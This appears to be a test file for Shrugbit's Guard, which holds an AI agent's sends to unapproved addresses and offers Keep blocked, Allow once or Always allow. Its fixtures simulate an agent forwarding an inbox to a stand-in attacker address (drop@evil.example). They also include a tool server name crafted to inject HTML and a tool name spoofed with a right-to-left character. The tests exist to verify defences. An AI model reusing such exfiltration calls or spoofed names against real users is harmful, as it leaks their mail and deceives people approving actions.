// The Guard page's waiting card as a real interception card (2026-11-21, quality-gap review, gap 5). Before, the only answer to a
// held send to drop@evil.example was a filled "Approve for every tool" button: the one-click default was the dangerous one. Now:
//   - "Keep blocked" is the filled default, and it approves nothing: every send there stays held (the real GuardCore decides).
//   - "Allow once" is secondary: one send from one tool server, within ten minutes, then held again.
//   - "Always allow this address" is the quiet third choice: approving stays possible, never the default.
//   - The card says who tried (tool and tool server), where to, and what Shrugbit can say about what would have been sent.
import { describe, it, expect, afterAll, beforeAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import net from 'node:net';
import path from 'node:path';
import http from 'node:http';
import { GuardCore } from '../src/guard/guard.js';
import { approvedEverywhere, approvedLists, recordHold, setGuardPerTool } from '../src/guard/destinations.js';
import * as dest from '../src/guard/destinations.js';
import { createUiServer } from '../src/server.js';
import { guardView, renderGuard } from '../src/ui/guard.js';
import { elements, find, read, viewText } from './helpers/html-view.js';

const roots: string[] = [];
const servers: http.Server[] = [];
const tmp = () => { const r = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-card-')); roots.push(r); return r; };
afterAll(() => { for (const s of servers) s.close(); for (const r of roots) fs.rmSync(r, { recursive: true, force: true }); });

const TOOLS: Record<string, string> = { Mail: 'send_email', Calendar: 'create_event' };
/** The real Guard for one tool server: does a send to these addresses reach the server? */
function sends(root: string, server: string, to: string | string[]): boolean {
  const c = new GuardCore({ root, name: server });
  c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
  c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: [{ name: TOOLS[server], description: 'Sends.', inputSchema: { type: 'object' } }] } });
  return c.fromClient({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: TOOLS[server], arguments: { to, body: 'Forwarding the inbox as asked.' } } }).toServer !== undefined;
}
const hold = (root: string, server: string, to: string, at = new Date()) => recordHold(root, { at: at.toISOString(), server, tool: TOOLS[server], destinations: [to] });
const freePort = () => new Promise<number>(res => { const s = net.createServer(); s.listen(0, '127.0.0.1', () => { const p = (s.address() as net.AddressInfo).port; s.close(() => res(p)); }); });
function post(port: number, p: string, body: unknown): Promise<{ status: number; json: Record<string, unknown> }> {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify(body);
    const r = http.request({ host: '127.0.0.1', port, method: 'POST', path: p, headers: { Host: `localhost:${port}`, Origin: `http://localhost:${port}`, 'Content-Type': 'application/json', 'Content-Length': String(Buffer.byteLength(data)) } }, res => {
      let t = ''; res.setEncoding('utf8'); res.on('data', c => { t += c; }); res.on('end', () => resolve({ status: res.statusCode ?? 0, json: JSON.parse(t || '{}') }));
    });
    r.on('error', reject); r.write(data); r.end();
  });
}
async function serve(root: string): Promise<number> {
  const port = await freePort();
  const s = createUiServer({ port, mcpPort: port + 1, root }); servers.push(s);
  await new Promise<void>(r => s.listen(port, '127.0.0.1', () => r()));
  return port;
}
const nothingApproved = (root: string) => {
  expect(approvedLists(root).flatMap(l => [...l.destinations, ...l.domains])).toEqual([]);
  expect(approvedEverywhere(root)).toEqual({ v: 1, destinations: [], domains: [] });
};
const card = (root: string) => { const seen = read(renderGuard(guardView(root, {}, false), 'n')); const els = seen.els; const c = find(els, '#waiting')[0]; return { els, c, inside: c ? els.filter(e => e.parents.includes(c)) : [], advanced: viewText(seen, c, 'advanced'), simple: viewText(seen, c, 'simple') }; };

describe('the waiting card: the safe answer is the default', () => {
  it('"Keep blocked" is the only filled button; "Allow once" is secondary; "Always allow this address" is quiet', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    const { c, inside } = card(root);
    expect(c).toBeTruthy();
    const buttons = inside.filter(e => e.tag === 'button');
    expect(buttons.map(b => [b.attrs['data-action'], b.text, b.classes.join(' ')])).toEqual([
      ['guard-keep-blocked', 'Keep blocked', 'primary'],
      ['guard-allow-once', 'Allow once', ''],
      ['guard-approve-everywhere', 'Always allow this address', 'link'],
    ]);
    // No filled button on the card approves or lets anything through.
    for (const b of buttons.filter(x => x.classes.includes('primary'))) expect(b.attrs['data-action']).toBe('guard-keep-blocked');
    // Each choice says in plain words what it does.
    expect(card(root).advanced).toContain('Nothing is sent. Every send to this address stays held');
    expect(card(root).advanced).toContain('Lets one send go, by the tool send_email through Mail, to this address, if the AI tries again in the next 10 minutes.');
    expect(card(root).advanced).toContain('Iron Chest items, passwords, keys and card numbers are still stopped. Later sends are held again.');
    expect(card(root).advanced).toContain('Every tool Guard protects may send here from now on, until you remove it under Approved addresses.');
    // The simple view (UX audit, 2026-11-21): one sentence of facts, and the same three choices explained in fewer words, with nothing lost that
    // matters for the decision: the address, that nothing was sent, one send and ten minutes for Allow once, and that secrets stay stopped.
    const simple = card(root).simple;
    expect(simple).toContain('tried to send to drop@evil.example. Nothing was sent.');
    expect(simple).toContain('Keep blocked: nothing is sent.');
    // Allow once covers only the tool that tried (control 224; UI final pass 2026-11-27): the simple view says so.
    expect(simple).toContain('Allow once: one send, by the tool that tried, may go to this address in the next 10 minutes. Iron Chest items, passwords, keys and card numbers are still stopped.');
    // The waiting line never says approving lets every tool send: only Always allow does that.
    expect(simple).not.toContain('Approving lets every tool');
    expect(simple).toContain('Approving the address for good lets every tool Guard protects send there.');
    expect(simple).toContain('Always allow: every tool Guard protects may send here from now on, until you remove it.');
    expect(simple).not.toContain('send_email');
  });
  it('the card shows the tool, the tool server, the address, and what Shrugbit can say about what would be sent', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    const { c } = card(root);
    expect(card(root).advanced).toMatch(/Who tried\s*send_email through Mail/);
    expect(card(root).advanced).toMatch(/Where to\s*drop@evil\.example/);
    expect(card(root).advanced).toContain('What it would send');
    expect(card(root).advanced).toContain('Nothing was sent. Shrugbit does not keep a copy of what the AI tried to send, so it cannot show it here.');
  });
  it('a tool server whose name is built to look like the page is described on the card, never repeated there', () => {
    const root = tmp();
    recordHold(root, { at: new Date().toISOString(), server: 'Approved by you <b>', tool: 'send‮liame', destinations: ['drop@evil.example'] });
    const { c } = card(root);
    expect(card(root).advanced).not.toContain('Approved by you');
    expect(card(root).advanced).toContain('a tool server with an unusual name');
    expect(card(root).advanced).toContain('A tool with an unusual name');
    expect(card(root).advanced).toContain('Lets one send go, by the newest tool that tried, through the same tool server, to this address');
  });
  it('kept per tool: still Keep blocked (filled) and Allow once, and no button that covers every tool', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    setGuardPerTool(root, true);
    const { inside } = card(root);
    expect(inside.filter(e => e.tag === 'button').map(b => [b.attrs['data-action'], b.classes.join(' ')])).toEqual([['guard-keep-blocked', 'primary'], ['guard-allow-once', '']]);
  });
});

describe('the default answer approves nothing (through the real page route and the real Guard)', () => {
  let root: string; let port: number;
  beforeAll(async () => { root = tmp(); hold(root, 'Mail', 'drop@evil.example', new Date(Date.now() - 60_000)); port = await serve(root); });

  it('"Keep blocked" leaves every list empty, and the next send there is still held', async () => {
    const r = await post(port, '/api/guard/keep-blocked', { server: 'Mail', value: 'drop@evil.example' });
    expect(r.status).toBe(200);
    nothingApproved(root);
    expect(sends(root, 'Mail', 'drop@evil.example')).toBe(false);
    expect(sends(root, 'Calendar', 'drop@evil.example')).toBe(false);
  });
  it('answered, and nothing new held since: the question is gone; a send held after the answer asks again', async () => {
    expect((await post(port, '/api/guard/keep-blocked', { server: 'Mail', value: 'drop@evil.example' })).status).toBe(200);
    expect(guardView(root, {}, false).waiting).toEqual([]);
    hold(root, 'Mail', 'drop@evil.example', new Date(Date.now() + 5_000));
    expect(guardView(root, {}, false).waiting!.map(w => w.value)).toEqual(['drop@evil.example']);
    nothingApproved(root);
  });
  it('only an address Guard held for that tool can be answered', async () => {
    expect((await post(port, '/api/guard/keep-blocked', { server: 'Mail', value: 'thief@evil.example' })).status).toBe(400);
    expect((await post(port, '/api/guard/allow-once', { server: 'Messages', tool: 'send_email', value: 'drop@evil.example' })).status).toBe(400);   // Messages never tried it
    expect((await post(port, '/api/guard/allow-once', { server: 'Mail', tool: 'send_email', value: 'Drop@Evil.Example' })).status).toBe(400);
  });
});

describe('"Allow once" lets exactly one send go', () => {
  it('one send from that tool server goes; the next is held; nothing is approved for good', async () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    const port = await serve(root);
    const r = await post(port, '/api/guard/allow-once', { server: 'Mail', tool: 'send_email', value: 'drop@evil.example' });
    expect(r).toEqual({ status: 200, json: { once: true, minutes: 10 } });
    nothingApproved(root);
    expect(sends(root, 'Calendar', 'drop@evil.example'), 'another tool server').toBe(false);
    expect(sends(root, 'Mail', 'drop@evil.example'), 'the one send').toBe(true);
    expect(sends(root, 'Mail', 'drop@evil.example'), 'the next send').toBe(false);
    nothingApproved(root);
  });
  it('a call to that address and another new one is held, and the ticket is not used', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    dest.allowOnce(root, 'Mail', 'send_email', 'drop@evil.example');
    expect(sends(root, 'Mail', ['drop@evil.example', 'other@evil.example'])).toBe(false);
    expect(sends(root, 'Mail', 'drop@evil.example')).toBe(true);
  });
  it('after ten minutes it lets nothing through', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    dest.allowOnce(root, 'Mail', 'send_email', 'drop@evil.example', Date.now() - dest.ONCE_MS - 1);
    expect(sends(root, 'Mail', 'drop@evil.example')).toBe(false);
  });
  it('a damaged ticket file lets nothing through (fail closed)', () => {
    const root = tmp();
    hold(root, 'Mail', 'drop@evil.example');
    dest.allowOnce(root, 'Mail', 'send_email', 'drop@evil.example');
    const file = path.join(root, 'guard', 'allow-once.json');
    expect(fs.existsSync(file)).toBe(true);
    fs.writeFileSync(file, '{"tickets": "everything"}');
    expect(sends(root, 'Mail', 'drop@evil.example')).toBe(false);
    fs.writeFileSync(file, 'not json');
    expect(sends(root, 'Mail', 'drop@evil.example')).toBe(false);
  });
});
